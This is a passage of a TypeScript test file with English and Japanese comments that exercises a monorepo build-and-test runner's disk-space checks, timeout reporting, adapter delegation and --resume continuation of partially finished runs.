    pkg('packages/a', {
      name: '@x/a',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    writePlan(['packages/a/src/x.ts']);
    statfsSyncMock.mockReturnValue({ bavail: 5.4e8, bsize: 1 }); // ~0.5G free （空き容量は約 0.5 GB）

    const calls: string[] = [];
    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: true,
      exec: (command) => {
        calls.push(command);
        return {
          command,
          exitCode: 0,
          seconds: 1,
          timedOut: false,
          output: '',
        };
      },
    });

    expect(calls).toEqual([]);
    expect(rep.ok).toBe(false);
    expect(rep.build).toEqual([]);
    expect(rep.test).toEqual([]);
    expect(rep.note).toContain('Insufficient disk space (0.5G free');
    expect(rep.note).toContain('informational');
    expect(rep.note).not.toContain('Critical');
  });

  it('still builds a warm tree between the build floor and the install floor', () => {
    // ~2G free fails the 3 GiB install gate but the install is not needed here
    // (the tree is complete), and it clears the 1 GiB build floor — so the run
    // proceeds. The two floors exist so a warm tree is not refused an install
    // it was never going to run.
    //
    // 日本語
    // 約 2G の空きは 3 GiB のインストールゲートには通らないが、ここではインストールは不要（ツリーは完全）で、
    // 1 GiB のビルド下限は超えている — なので実行は進む。2 つの下限があるのは、ウォームな（インストール済みの）
    // ツリーが、どうせ実行しないインストールのせいで拒否されないようにするためである。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/a', {
      name: '@x/a',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    writePlan(['packages/a/src/x.ts']);
    statfsSyncMock.mockReturnValue({ bavail: 2.2e9, bsize: 1 }); // ~2G free （空き容量は約 2 GB）

    const calls: string[] = [];
    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: true,
      exec: (command) => {
        calls.push(command);
        return {
          command,
          exitCode: 0,
          seconds: 1,
          timedOut: false,
          output: '',
        };
      },
    });

    expect(calls.some((c) => c.startsWith('npm ci'))).toBe(false);
    expect(calls).toContain('npm run build --workspace="packages/a"');
    expect(rep.ok).toBe(true);
  });

  it('proceeds when statfs itself is unavailable — the preflight must not invent failures', () => {
    // `statfsSync` does not exist on every platform. An unmeasurable disk lets
    // the run proceed; the preflight exists to prevent failures, not cause them.
    //
    // 日本語
    // `statfsSync` はすべてのプラットフォームにあるわけではない。測定できないディスクなら実行を進める。
    // 事前チェックは失敗を防ぐためにあり、失敗を引き起こすためにあるのではない。
    // 【補足】mockImplementation で statfsSync が例外を投げる状況を再現する。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/a', {
      name: '@x/a',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    writePlan(['packages/a/src/x.ts']);
    rmSync(join(root, 'node_modules'), { recursive: true, force: true });
    statfsSyncMock.mockImplementation(() => {
      throw new Error('ENOSYS: statfs not supported');
    });

    const calls: string[] = [];
    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: true,
      exec: (command, cwd) => {
        calls.push(command);
        if (command.startsWith('npm ci')) {
          mkdirSync(join(cwd, 'node_modules'), { recursive: true });
          writeFileSync(join(cwd, 'node_modules', '.package-lock.json'), '{}');
        }
        return {
          command,
          exitCode: 0,
          seconds: 1,
          timedOut: false,
          output: '',
        };
      },
    });

    expect(calls.some((c) => c.startsWith('npm ci'))).toBe(true);
    expect(calls).toContain('npm run build --workspace="packages/a"');
    expect(rep.ok).toBe(true);
  });

  it('frames a TEST timeout as infrastructure, not a defect to correlate', () => {
    // A test that runs out of time fails (exitCode null), but the note must not tell
    // the agent to "correlate it with the diff — a failure is a Critical"; the brief
    // says timeouts are infrastructure, and the agent trusts the data over its
    // instructions.
    //
    // 日本語
    // 時間切れになったテストは失敗する（exitCode null）が、注記はエージェントに「差分と突き合わせよ —
    // 失敗は Critical だ」と言ってはならない。brief はタイムアウトをインフラ要因と述べており、
    // エージェントは自分への指示よりデータを信用する。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/a', {
      name: '@x/a',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    writePlan(['packages/a/src/x.ts']);

    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: (command) =>
        command.startsWith('npm test')
          ? { command, exitCode: null, seconds: 60, timedOut: true, output: '' }
          : { command, exitCode: 0, seconds: 1, timedOut: false, output: '' },
    });

    expect(rep.ok).toBe(false);
    expect(rep.timedOut).toEqual(['npm test --workspace="packages/a"']);
    expect(rep.note).toContain('infrastructure');
    expect(rep.note).not.toContain('Critical');
    expect(rep.note).not.toContain('Correlate');
  });

  it('routes the run through the selected toolchain adapter (pins the delegation)', () => {
    // This PR's whole change is that runBuildTest selects an adapter and delegates
    // to adapter.run. Nothing else pinned that boundary: reverting the facade to the
    // old inline implementation kept every report-shape test green. Spy on the
    // adapter so a revert (adapter never called) turns this red.
    //
    // 日本語
    // この PR の変更の全体は、runBuildTest がアダプターを選んで adapter.run に委譲すること。他にその境界を
    // 固定するものは無かった: ファサードを旧来のインライン実装に戻しても、レポート形状のテストはすべて緑のままだった。
    // アダプターをスパイ（spy）することで、元に戻す変更（アダプターが一度も呼ばれない）でこれが赤になるようにする。
    // 【補足】vi.spyOn は本物の実装を呼びつつ呼び出しを記録する（Mockito の spy に相当）。最後に mockRestore() で戻す。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/a', { name: '@x/a', scripts: { build: 'exit 0' } });
    writePlan(['packages/a/src/x.ts']);

    const runSpy = vi.spyOn(npmToolchainAdapter, 'run');

    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      exec: okExec,
    });

    expect(runSpy).toHaveBeenCalledTimes(1);
    // The arguments are forwarded to the adapter unchanged.
    // 引数は変更されずにアダプターへ渡される。
    expect(runSpy).toHaveBeenCalledWith(
      expect.objectContaining({
        root,
        changedFiles: ['packages/a/src/x.ts'],
        timeout: 60,
        install: false,
        exec: expect.any(Function),
      }),
    );
    // And the report runBuildTest returns is the adapter's report with
    // exactly one addition: the run identity a future --resume verifies —
    // the root, and the tree-instance fingerprint of the dir it stat'd.
    //
    // 日本語
    // そして runBuildTest が返すレポートは、アダプターのレポートにちょうど 1 つ追加したもの:
    // 将来の --resume が検証する実行の同一性 — ルートと、stat したディレクトリのツリーインスタンス指紋。
    // 【補足】実際には executionBoundary（サンドボックス判定の結果）も付与されるため、期待値にはそれも含まれている。
    const st = statSync(root);
    expect(rep).toEqual({
      ...runSpy.mock.results[0]?.value,
      run: {
        root,
        tree: { ino: st.ino, birth: Math.round(st.birthtimeMs) },
        plan: Math.round(statSync(planPath).mtimeMs),
      },
      executionBoundary: {
        policy: 'off',
        prTrust: 'local-owner',
        executionClass: 'trusted-shared-kernel',
        backend: 'direct',
        escalationReasons: [],
        teardownStatus: 'not-applicable',
      },
    });
    runSpy.mockRestore();
  });

  it('defaults the adapter exec to the real runner when none is injected', () => {
    // Every other test injects a fake exec, so the production default path
    // (args.exec undefined -> the real `run`) had zero coverage. Dropping the
    // `?? run` fallback would hand the adapter exec: undefined and crash the first
    // real `qwen review build-test`. Mock the adapter to capture the args it
    // receives (so no real npm spawns) and pin that exec is a function.
    //
    // 日本語
    // 他のすべてのテストは偽の exec を注入するので、本番の既定経路（args.exec が undefined → 本物の `run`）は
    // カバレッジがゼロだった。`?? run` のフォールバックを落とすとアダプターに exec: undefined が渡り、
    // 最初の本物の `qwen review build-test` がクラッシュする。アダプターをモックして受け取った引数を捕捉し
    // （本物の npm は起動しない）、exec が関数であることを固定する。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/a', { name: '@x/a', scripts: { build: 'exit 0' } });
    writePlan(['packages/a/src/x.ts']);

    let receivedExec: unknown;
    const runSpy = vi
      .spyOn(npmToolchainAdapter, 'run')
      .mockImplementation((args) => {
        receivedExec = args.exec;
        return {
          toolchain: 'npm',
          affected: [],
          buildSet: [],
          widenedWith: [],
          install: null,
          build: [],
          test: [],
          ok: true,
          timedOut: [],
          note: '',
        };
      });

    runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 60,
      install: false,
      // no `exec` — exercise the production default path
      // `exec` 無し — 本番の既定経路を通す
    });

    expect(receivedExec).toBeTypeOf('function');
    runSpy.mockRestore();
  });
  it('marks a suite killed on a BUDGET-shortened deadline as clamped', () => {
    // Provisional, not a verdict: the suite was not too slow, the call was too
    // late. Without the flag the entry is indistinguishable from a genuinely
    // hanging suite, and `--resume` has no way to know it is worth retrying —
    // which is how PR #9113 spent 286s of a 570s call on a suite that needed
    // 401s and left no trace that it deserved another window.
    //
    // 日本語
    // 暫定的なものであって判定ではない: スイートが遅すぎたのではなく、呼び出しが遅すぎた。このフラグが無いと、
    // そのエントリは本当にハングしているスイートと区別がつかず、`--resume` には再試行する価値があると知る手段が無い —
    // PR #9113 では、401 秒必要なスイートに 570 秒の呼び出しのうち 286 秒を費やし、もう一度枠を与えるべきだという
    // 痕跡を何も残さなかった。
    // 【補足】clamped = 予算の残りによって期限が本来の --timeout より短く切り詰められた状態で kill されたこと。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/core', {
      name: '@x/core',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    writePlan(['packages/core/src/a.ts']);

    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 600,
      budget: 20,
      install: false,
      exec: (command, _cwd, timeoutMs) => ({
        command,
        exitCode: command.startsWith('npm test') ? null : 0,
        seconds: 1,
        timedOut: command.startsWith('npm test'),
        output: '',
        deadlineMs: timeoutMs,
      }),
    });

    const suite = rep.test[0];
    expect(suite.timedOut).toBe(true);
    expect(suite.clamped).toBe(true);
    // Its own deadline was never in play — the budget's remainder was.
    // スイート自身の期限は一度も効いていない — 効いたのは予算の残りだ。
    expect(suite.deadlineMs).toBeLessThan(600_000);
  });

  it('does NOT mark a suite that timed out on its OWN deadline', () => {
    // The opposite case, and the reason the flag is not just "timedOut": a
    // suite given its full deadline and still hanging is a real timeout, and
    // resuming it would spend another whole call reproducing it.
    //
    // 日本語
    // 逆のケースであり、フラグが単なる "timedOut" ではない理由: 期限をまるごと与えられてもなおハングする
    // スイートは本物のタイムアウトで、再開すれば再現のためにもう 1 回分の呼び出しを丸ごと費やすことになる。
    writeFileSync(
      join(root, 'package.json'),
      JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
    );
    pkg('packages/core', {
      name: '@x/core',
      scripts: { build: 'exit 0', test: 'exit 0' },
    });
    writePlan(['packages/core/src/a.ts']);

    const rep = runBuildTest({
      plan: planPath,
      worktree: root,
      timeout: 5,
      budget: 600,
      install: false,
      exec: (command, _cwd, timeoutMs) => ({
        command,
        exitCode: command.startsWith('npm test') ? null : 0,
        seconds: 1,
        timedOut: command.startsWith('npm test'),
        output: '',
        deadlineMs: timeoutMs,
      }),
    });

    expect(rep.test[0].timedOut).toBe(true);
    expect(rep.test[0].clamped).toBeUndefined();
  });

  describe('--resume: the ceiling is per call, not per run', () => {
    // The arithmetic that forces this: on the reviewed repo, install (24s) +
    // the builds + `packages/core` (106s) + `packages/cli` (401s, measured) is
    // already past a 570s budget, before four more suites. One call cannot
    // finish; a second one can carry on where it stopped.
    //
    // 日本語
    // これを強いる計算: レビュー対象のリポジトリでは、インストール（24 秒）+ ビルド + `packages/core`（106 秒）+
    // `packages/cli`（401 秒、実測）だけで、残り 4 スイートの前にすでに 570 秒の予算を超えている。1 回の呼び出しでは
    // 終わらない。2 回目の呼び出しが、止まったところから続けられる。
    // 【補足】--resume は、前回の呼び出しが --out に書いたレポートを読み、未実行・切り詰められたスイートだけを
    // 実行して結果をマージする機能。以下のテストは、その継続が安全であること（同一性の検証、再実行しないこと、
    // 注記や ok の再計算、不正なレポートの拒否）を検証する。
    /** The instance fingerprint the identity check verifies — of a live dir. （同一性チェックが検証する、実在ディレクトリのインスタンス指紋（inode と作成時刻）。） */
    const treeOf = (dir: string): { ino: number; birth: number } => {
      const st = statSync(dir);
      return { ino: st.ino, birth: Math.round(st.birthtimeMs) };
    };
    /** A report `run` stamp matching THIS test's tree, as a fresh call writes. （新規の呼び出しが書くのと同じ、このテストのツリーに一致するレポートの `run` スタンプ。） */
    const runId = (dir: string = root): object => ({
      root: dir,
      tree: treeOf(dir),
      // The per-round discriminator: the plan the fixture just wrote.
      // ラウンドごとの識別子: フィクスチャが今書いたプランの mtime。
      plan: Math.round(statSync(planPath).mtimeMs),
    });

    // 【補足】core と、それに依存する a・b の 3 パッケージ構成を作るヘルパー。okResult は成功の CommandResult を作る。
    const threePackages = (): void => {
      writeFileSync(
        join(root, 'package.json'),
        JSON.stringify({ name: 'r', workspaces: ['packages/*'] }),
      );
      pkg('packages/core', {
        name: '@x/core',
        scripts: { build: 'exit 0', test: 'exit 0' },
      });
      pkg('packages/a', {
        name: '@x/a',
        dependencies: { '@x/core': '*' },
        scripts: { build: 'exit 0', test: 'exit 0' },
      });
      pkg('packages/b', {
        name: '@x/b',
        dependencies: { '@x/core': '*' },
        scripts: { build: 'exit 0', test: 'exit 0' },
      });
      writePlan(['packages/core/src/a.ts']);
    };

    const okResult = (command: string): CommandResult => ({
      command,
      exitCode: 0,
      seconds: 1,
      timedOut: false,
      output: '',
    });

    // 【補足】継続時に注記は書き直されるが、「ルートのビルドは実行されなかった」という一文は再び（1 回だけ）載ること。
    it('says again that the root build did not run, though it rewrites the note', () => {
      threePackages();
      const outPath = join(root, 'report.json');
      writeFileSync(
        outPath,
        JSON.stringify({
          toolchain: 'npm',
          run: runId(),
          affected: ['packages/core'],
          buildSet: ['packages/core', 'packages/a', 'packages/b'],
          widenedWith: [],
          install: okResult('npm ci --no-audit --no-fund'),
          build: [okResult('npm run build --workspace="packages/core"')],
          test: [okResult('npm test --workspace="packages/core"')],
          ok: true,
          timedOut: [],
          note: 'the whole-call budget was spent with 2 suite(s) still to run',
          skippedRootBuild: 'scripts/build.js',
          testScope: {
            workspaces: ['packages/core'],
            notRun: ['packages/a', 'packages/b'],
            caveat: 'the whole-call budget was spent',
          },
        }),
      );
      const rep = runBuildTest({
        plan: planPath,
        worktree: root,
        out: outPath,
        timeout: 60,
        install: true,
        resume: true,
        exec: okResult,
      });
      expect(rep.note).toContain('Continued from a previous build-test call');
      expect(rep.note).toContain(
        'The root `build` did not run: it runs `scripts/build.js`',
      );
      // Once: the continuation writes a new note, it does not append to one.
      // 1 回だけ: 継続は新しい注記を書くのであって、既存の注記に追記するのではない。
      expect(rep.note.split('did not run:')).toHaveLength(2);
      expect(rep.skippedRootBuild).toBe('scripts/build.js');
    });

    /** A report whose `packages/core` suite died as `core` says, with two left. （`packages/core` のスイートが引数 `core` のとおりに死に、2 つが残っているレポート。） */
    const reportWithCoreSuite = (
      core: CommandResult,
      extra: object = {},
    ): string => {
      const outPath = join(root, 'report.json');
      writeFileSync(
        outPath,
        JSON.stringify({
          toolchain: 'npm',
          run: runId(),
          affected: ['packages/core'],
          buildSet: ['packages/core', 'packages/a', 'packages/b'],
          widenedWith: [],
          install: okResult('npm ci --no-audit --no-fund'),
          build: [okResult('npm run build --workspace="packages/core"')],
          test: [core],
          ok: false,
          timedOut: [],
          note: 'the whole-call budget was spent with 2 suite(s) still to run',
          testScope: {
            workspaces: ['packages/core'],
            notRun: ['packages/a', 'packages/b'],
            caveat: 'the whole-call budget was spent',
          },
          ...extra,
        }),
      );
      return outPath;
    };

    // 【補足】前回の呼び出しから引き継いだスイートのヒープ枯渇・SIGKILL の説明が、書き直された注記にも再び載ること。
    it('says again how a carried suite died of memory, though it rewrites the note', () => {
      threePackages();
      for (const [core, said] of [
        [
          {
            ...okResult('npm test --workspace="packages/core"'),
            exitCode: 134,
            output: 'npm error command failed',
            heapExhausted: true,
          },
          '1 command(s) ran out of JavaScript heap',
        ],
        [
          {
            ...okResult('npm test --workspace="packages/core"'),
            exitCode: 137,
            output: 'Killed',
          },
          '1 command(s) were killed (SIGKILL)',
        ],
      ] as const) {
        const rep = runBuildTest({
          plan: planPath,
          worktree: root,
          out: reportWithCoreSuite(core),
          timeout: 60,
          install: true,
          resume: true,
          exec: okResult,
        });
        expect(rep.note).toContain('Continued from a previous build-test call');
        expect(rep.note).toContain(said);
        expect(rep.note).toContain("within the diff's reach");
        expect(rep.note).not.toContain('Correlate');
      }
    });

    // 【補足】skippedRootBuild が空でない文字列でないレポートは、改ざん・破損として拒否すること。
    it('refuses a report whose skippedRootBuild is not a non-empty string', () => {
      threePackages();
      for (const skippedRootBuild of [{}, '', 42]) {
        const out = reportWithCoreSuite(
          okResult('npm test --workspace="packages/core"'),
          { ok: true, skippedRootBuild },
        );
        expect(() =>
          runBuildTest({
            plan: planPath,
            worktree: root,
            out,
            timeout: 60,
            install: true,
            resume: true,
            exec: okResult,
          }),
        ).toThrow(/is not one/);
      }
    });

    it('runs what the previous call left, and re-runs nothing it already did', () => {
      threePackages();
      const outPath = join(root, 'report.json');
      writeFileSync(
        outPath,
        JSON.stringify({
          toolchain: 'npm',
          run: runId(),
          affected: ['packages/core'],
          buildSet: ['packages/core', 'packages/a', 'packages/b'],
          widenedWith: [],
          install: okResult('npm ci --no-audit --no-fund'),
          build: [okResult('npm run build --workspace="packages/core"')],
          test: [okResult('npm test --workspace="packages/core"')],
          ok: true,
          timedOut: [],
          note: 'the whole-call budget was spent with 2 suite(s) still to run',
          testScope: {
            workspaces: ['packages/core'],
            notRun: ['packages/a', 'packages/b'],
            caveat: 'the whole-call budget was spent',
          },
        }),
      );

      const calls: string[] = [];
      const rep = runBuildTest({
        plan: planPath,
        worktree: root,
        out: outPath,
        timeout: 60,
        install: true,
        resume: true,
        exec: (command) => {
          calls.push(command);
          return okResult(command);
        },
      });

      // Only the two unrun suites. No install, no build: the tree the previous
      // call compiled is still there, and paying for it inside a second
      // ceiling is exactly the budget this exists to protect.
      //
      // 日本語
      // 未実行の 2 スイートだけ。インストールもビルドも無し: 前回の呼び出しがコンパイルしたツリーはまだあり、
      // 2 回目の上限時間の中でその費用を払うことこそ、この仕組みが守るべき予算の浪費である。
      expect(calls).toEqual([
        'npm test --workspace="packages/a"',
        'npm test --workspace="packages/b"',
      ]);
      expect(rep.test.map((t) => t.command)).toEqual([
        'npm test --workspace="packages/core"',
        'npm test --workspace="packages/a"',
        'npm test --workspace="packages/b"',
      ]);
      expect(rep.build).toHaveLength(1);
      expect(rep.testScope?.workspaces).toEqual([
        'packages/core',
        'packages/a',
        'packages/b',
      ]);
      expect(rep.testScope?.notRun).toBeUndefined();
      expect(rep.ok).toBe(true);
      // The note being continued said suites were still to run. They are not.
      // 継続元の注記は「まだ実行すべきスイートがある」と言っていた。もう無い。
      expect(rep.note).not.toContain('still to run');
      expect(rep.note).toContain('Continued from a previous build-test call');
    });

    it('replaces a CLAMPED timeout with its full-deadline result', () => {
      // The #9113 shape: the suite was admitted with 286s of its 300s deadline
      // and killed. It is not a slow suite — it is a late start, and the
      // report must not carry both the kill and the real result.
      //
      // 日本語
      // 開始が遅かったのであり、レポートは kill と本当の結果の両方を持ってはならない。
      threePackages();
      const outPath = join(root, 'report.json');
      const killed = {
        command: 'npm test --workspace="packages/a"',
        exitCode: null,
        seconds: 286,
        timedOut: true,
        output: '',
        deadlineMs: 286_000,
        clamped: true,
      };
      writeFileSync(
        outPath,
        JSON.stringify({
          toolchain: 'npm',
          run: runId(),
          affected: ['packages/core'],
          buildSet: ['packages/core', 'packages/a'],
          widenedWith: [],
          install: null,
          build: [okResult('npm run build --workspace="packages/core"')],
          test: [okResult('npm test --workspace="packages/core"'), killed],
          ok: false,
          timedOut: [killed.command],
          note: '1 command(s) ran out of time',
          testScope: { workspaces: ['packages/core', 'packages/a'] },
        }),
      );

      const deadlines: number[] = [];
      const rep = runBuildTest({
        plan: planPath,
        worktree: root,
        out: outPath,
        timeout: 60,
        install: true,
        resume: true,
        exec: (command, _cwd, timeoutMs) => {
          deadlines.push(timeoutMs);
          return okResult(command);
        },
      });

      // One entry for the command, and it is the one that finished.
      // そのコマンドのエントリは 1 つで、それは完了したほうである。
      const entries = rep.test.filter((t) => t.command === killed.command);
      expect(entries).toHaveLength(1);
      expect(entries[0].timedOut).toBe(false);
      expect(entries[0].clamped).toBeUndefined();
      // A full deadline, not the shortened one that killed it.
      // 期限は丸ごと与えられた。kill の原因となった短縮された期限ではない。
      expect(deadlines).toEqual([60_000]);
      // `ok` is recomputed: the only failure was the timeout just superseded.
      // `ok` は再計算される: 唯一の失敗は、今置き換えられたタイムアウトだった。
      expect(rep.ok).toBe(true);
      expect(rep.timedOut).toEqual([]);
    });

    it('refuses to run suites against packages the previous call never built', () => {
      // A suite against artifacts that were never compiled manufactures
      // failures the diff did not cause. A continuation skips the build, so it
      // cannot clear this — it says so instead of pretending.
      //
      // 日本語
      // コンパイルされていない成果物に対するスイートは、差分が原因ではない失敗をでっち上げる。継続はビルドを
      // スキップするのでこれを解消できない — ふりをせず、そう述べる。
      threePackages();
      const outPath = join(root, 'report.json');
      writeFileSync(
        outPath,
        JSON.stringify({
          toolchain: 'npm',
          run: runId(),
          affected: ['packages/core'],
          buildSet: ['packages/core', 'packages/a'],
          notBuilt: ['packages/a'],
          widenedWith: [],
          install: null,
          build: [okResult('npm run build --workspace="packages/core"')],
          test: [],
          ok: false,
          timedOut: [],
          note: 'the build phase reached the whole-call budget',
          testScope: { workspaces: [], notRun: ['packages/a'] },
        }),
      );

      const calls: string[] = [];
      const rep = runBuildTest({
        plan: planPath,
        worktree: root,
        out: outPath,
        timeout: 60,
        install: true,
        resume: true,
        exec: (command) => {
          calls.push(command);
          return okResult(command);
        },
      });

      expect(calls).toEqual([]);
      expect(rep.note).toContain('unbuilt');
      expect(rep.note).toContain('without --resume');
    });

    it('refuses --resume with --build-only — the pair names no work', () => {
      // The continuation dispatch precedes every buildOnly branch, so the
      // flag was silently ignored: a resume reuses the build and runs suites,
      // a build-only probe does the opposite — together they ask for nothing.
      //
      // 日本語
      // 継続のディスパッチはすべての buildOnly 分岐より前にあるので、このフラグは黙って無視されていた:
      // 再開はビルドを再利用してスイートを実行し、build-only プローブはその逆を行う — 両方合わせると何も要求していない。
      threePackages();
      const outPath = join(root, 'report.json');
      writeFileSync(outPath, JSON.stringify({ toolchain: 'npm' }));
      expect(() =>
        runBuildTest({
          plan: planPath,
          worktree: root,
          out: outPath,
          timeout: 60,
          install: true,
          resume: true,
          buildOnly: true,
          exec: okResult,
        }),
      ).toThrow(/contradict each other/);
    });

    // 【補足】--out が無い、またはレポートファイルが存在しない --resume は、修正方法を示すエラーで拒否すること。
    it('refuses a resume with no report to continue, naming the fix', () => {
      threePackages();
      expect(() =>
        runBuildTest({
          plan: planPath,
          worktree: root,
          timeout: 60,
          install: true,
          resume: true,
          exec: okResult,
        }),
      ).toThrow(/--resume needs --out/);

      expect(() =>
        runBuildTest({
          plan: planPath,
          worktree: root,
          out: join(root, 'no-such-report.json'),
          timeout: 60,
          install: true,
          resume: true,
          exec: okResult,
        }),
      ).toThrow(/without\n?\s*--resume first|Run build-test without/);
    });

    it('distinguishes "no suite ever ran" from "every suite ran"', () => {
      // Both reach the nothing-to-do branch, and they are opposite facts. A
      // run that ended before its test phase — a failed install, the
      // disk-space gate, a budget spent during the build, a --build-only
      // probe — carries no scope for a continuation to read, and telling its
      // reader every suite was reached is prose contradicting the evidence
      // beside it.
      //
      // 日本語
      // どちらも「やることが無い」分岐に到達するが、正反対の事実である。テストフェーズの前に終わった実行 —
      // インストール失敗、ディスク容量ゲート、ビルド中に予算切れ、--build-only プローブ — は継続が読むべき
      // スコープを持たず、その読み手に「すべてのスイートに到達した」と伝えるのは、すぐ横にある証拠と矛盾する文章だ。
      threePackages();
      const outPath = join(root, 'report.json');
      writeFileSync(
        outPath,
        JSON.stringify({
          toolchain: 'npm',
          run: runId(),
          affected: ['packages/core'],
          buildSet: ['packages/core'],
          widenedWith: [],
          install: {
            command: 'npm ci --no-audit --no-fund',
            exitCode: 1,
            seconds: 3,
            timedOut: false,
            output: 'ENOSPC',
          },
          build: [],
          test: [],
          ok: false,
          timedOut: [],
          note: 'the install failed',
        }),
      );

      const calls: string[] = [];
      const rep = runBuildTest({
        plan: planPath,
        worktree: root,
        out: outPath,
        timeout: 60,
        install: true,
        resume: true,
        exec: (command) => {
          calls.push(command);
          return okResult(command);
        },
      });

      expect(calls).toEqual([]);
      expect(rep.note).toContain('ended before its test phase');
      expect(rep.note).toContain('no suite ran');
      expect(rep.note).not.toContain('reached every suite');
    });

    it('a COMPLETED zero-suite run is not "ended before its test phase"', () => {
      // A single-root package with no test script finishes a fresh run
      // completely: test [], no scope, ok true. Calling that "ended before
      // its test phase" was self-contradictory beside the report's own note
      // ("defines no test script, so no tests ran"), and its re-run advice
      // re-derived the same zero-suite answer at the price of a full fresh
      // install+build. The split is structural — ok and the buildOnly stamp
      // — never the note's prose.
      //
      // 日本語
      // テストスクリプトの無い単一ルートのパッケージは、新規の実行を完全に終える: test は []、スコープ無し、
      // ok は true。それを「テストフェーズの前に終わった」と呼ぶのは、レポート自身の注記（"defines no test script,
      // so no tests ran"）と並べると自己矛盾で、その再実行の助言は、新規のインストール＋ビルド丸ごとの代償を払って
      // 同じ「スイート 0 個」の答えを導き直すだけだった。この区別は構造的なもの — ok と buildOnly スタンプ — であり、
      // 決して注記の文章ではない。
      threePackages();
      const outPath = join(root, 'report.json');
      const base = {
        toolchain: 'npm',
        run: runId(),
        affected: ['packages/core'],
        buildSet: ['packages/core'],
        widenedWith: [],
        install: okResult('npm ci --no-audit --no-fund'),
        build: [okResult('npm run build --workspace="packages/core"')],
        test: [],
        ok: true,
        timedOut: [],
        note: 'the package defines no test script, so no tests ran',
      };
      writeFileSync(outPath, JSON.stringify(base));
      const attempt = () =>
        runBuildTest({
          plan: planPath,
          worktree: root,
          out: outPath,
          timeout: 60,
          install: true,
          resume: true,
          exec: okResult,
        });
      const completed = attempt();
      expect(completed.note).toContain('completed with no suite to run');
      expect(completed.note).not.toContain('ended before its test phase');
      expect(completed.note).not.toContain('Re-run build-test');

      // The deliberate probe keeps the early-end message: its report has no
      // tests and no scope BY CHOICE, and only the stamp tells it apart.
      //
      // 日本語
      // 意図的なプローブは早期終了のメッセージを保つ: そのレポートにはテストもスコープも「意図的に」無く、
      // それを区別するのはスタンプだけである。
      writeFileSync(outPath, JSON.stringify({ ...base, buildOnly: true }));
      expect(attempt().note).toContain('ended before its test phase');

      // And the budget-floor shape keeps it too — build green, ok true, no
      // scope, but the fresh path stamped that the test phase ran nothing.
      // This is the shape whose real suite the false-completion answer
      // certified as finished.
      //
      // 日本語
      // そして予算下限の形もそれを保つ — ビルドは緑、ok は true、スコープ無しだが、新規経路は「テストフェーズで
      // 何も実行しなかった」とスタンプした。これは、誤った完了の答えが本物のスイートを完了済みと認定してしまった形である。
      writeFileSync(
        outPath,
        JSON.stringify({ ...base, endedBeforeTests: true }),
      );
      const floored = attempt();
      expect(floored.note).toContain('ended before its test phase');
      expect(floored.note).toContain('Re-run build-test without --resume');
      expect(floored.note).not.toContain('completed with no suite to run');
    });

    it('a continuation that runs suites drops the stale endedBeforeTests stamp', () => {
      // The stamp is a phase-level claim — "the test phase ENTERED and ran
      // nothing" — and the merge must recompute it for the same staleness
      // reason it recomputes `ok`, `note`, and `caveat`: a continuation that
      // runs the starved suites falsifies it. Persisting the stale stamp
      // beside a non-empty test[] would assert "nothing ran" for a run that
      // ran — and the stamp exists so a reader never has to parse prose.
      //
      // 日本語
      // このスタンプはフェーズ単位の主張 —「テストフェーズに入り、何も実行しなかった」— であり、マージは
      // `ok`、`note`、`caveat` を再計算するのと同じ「古くなる」理由でこれを再計算しなければならない: 飢えていた
      // スイートを実行する継続はそれを偽にする。空でない test[] の横に古いスタンプを残すと、実行された実行について
      // 「何も実行されなかった」と主張することになる — そしてこのスタンプは、読み手が文章をパースしなくて済むように存在する。
      threePackages();
      const outPath = join(root, 'report.json');
      writeFileSync(
        outPath,
        JSON.stringify({
          toolchain: 'npm',
          run: runId(),
          affected: ['packages/core'],
          buildSet: ['packages/core', 'packages/a', 'packages/b'],
          widenedWith: [],
          install: null,
          build: [okResult('npm run build --workspace="packages/core"')],
          test: [],
          ok: true,
          endedBeforeTests: true,
          timedOut: [],
          note:
            'the whole-call budget (16s) was spent with 3 suite(s) still ' +
            'to run — not run: packages/a, packages/b, packages/core',
          testScope: {
            workspaces: [],
            notRun: ['packages/a', 'packages/b', 'packages/core'],
          },
        }),
      );

      const rep = runBuildTest({
        plan: planPath,
        worktree: root,
        out: outPath,
        timeout: 60,
        install: true,
        resume: true,
        exec: okResult,
      });

      expect(rep.test).toHaveLength(3);
      expect(rep.ok).toBe(true);
      // Suites ran, so the stamp is now false and must not survive the merge.
      // スイートが実行されたのでスタンプは偽になり、マージ後に残ってはならない。
      expect(rep.endedBeforeTests).toBeUndefined();
      expect(JSON.stringify(rep)).not.toContain('"endedBeforeTests"');
    });

    it('keeps reporting work left when a retry is killed AGAIN by the budget', () => {
      // The ordinary outcome when an expensive suite is admitted late: it is
      // re-clamped rather than finished. Reporting that as a completed run
      // (the first cut did) stops the next continuation and leaves a
      // provisional timeout as the suite's final verdict.
      //
      // 日本語
      // 高コストのスイートが遅れて受け入れられたときのごく普通の結果: 完了ではなく再び切り詰められる（re-clamped）。
      // それを完了した実行として報告すると（最初の実装はそうした）、次の継続が止まり、暫定的なタイムアウトが
